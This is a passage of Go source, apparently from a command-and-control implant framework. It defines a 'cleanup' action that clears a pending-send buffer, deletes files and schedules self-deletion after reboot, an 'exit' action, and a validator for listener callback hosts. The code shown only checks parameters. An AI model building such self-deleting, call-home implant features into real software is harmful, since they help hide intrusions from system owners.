		Type: "cleanup", Label: "清理", Description: "清空待发送缓冲，可删除指定相对路径或安排重启后删除自身",
		ParamsSchema: json.RawMessage(`{"type":"object","properties":{"delete_self":{"type":"boolean","default":false},"paths":{"type":"array","items":{"type":"string"},"maxItems":32}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			if _, err := paramBool(m, "delete_self", false); err != nil {
				return err
			}
			if rawPaths, ok := m["paths"]; ok && rawPaths != nil {
				paths, err := stringList(rawPaths)
				if err != nil {
					return fmt.Errorf("cleanup.paths must be a string array")
				}
				if len(paths) > 32 {
					return fmt.Errorf("cleanup.paths supports at most 32 paths")
				}
				for _, p := range paths {
					trimmed := strings.TrimSpace(p)
					if trimmed == "" || strings.ContainsRune(trimmed, 0) {
						return fmt.Errorf("cleanup.paths contains an invalid path")
					}
					norm := strings.ReplaceAll(trimmed, "\\", "/")
					if strings.HasPrefix(norm, "/") || (len(norm) >= 2 && norm[1] == ':') {
						return fmt.Errorf("cleanup.paths only allows relative paths: %q", p)
					}
					for _, seg := range strings.Split(norm, "/") {
						if seg == ".." {
							return fmt.Errorf("cleanup.paths may not contain '..': %q", p)
						}
					}
				}
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "exit", Label: "退出", Description: "结束载荷运行",
		ParamsSchema: json.RawMessage(`{"type":"object","properties":{"code":{"type":"integer","minimum":0,"maximum":255,"default":0}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			code, err := paramInt(m, "code", 0)
			if err != nil {
				return err
			}
			if code < 0 || code > 255 {
				return fmt.Errorf("exit.code must be in [0,255]")
			}
			return nil
		},
	})
}

func stringList(v any) ([]string, error) {
	arr, ok := v.([]any)
	if !ok {
		if ss, ok := v.([]string); ok {
			return ss, nil
		}
		return nil, fmt.Errorf("not an array")
	}
	out := make([]string, 0, len(arr))
	for _, it := range arr {
		s, ok := it.(string)
		if !ok {
			return nil, fmt.Errorf("array item is not a string")
		}
		out = append(out, s)
	}
	return out, nil
}

// ValidateListenerCallback rejects obviously invalid callback host values.
func validateCallbackHost(host string) error {
	host = strings.TrimSpace(host)
	if host == "" {
		return nil
	}
	if strings.ContainsAny(host, "/\\ \t\r\n") {
		return fmt.Errorf("invalid callback host %q", host)
	}
	if net.ParseIP(host) == nil && !strings.Contains(host, ".") && !strings.EqualFold(host, "localhost") {
		return fmt.Errorf("callback host %q must be an IP or FQDN", host)
	}
	return nil
}
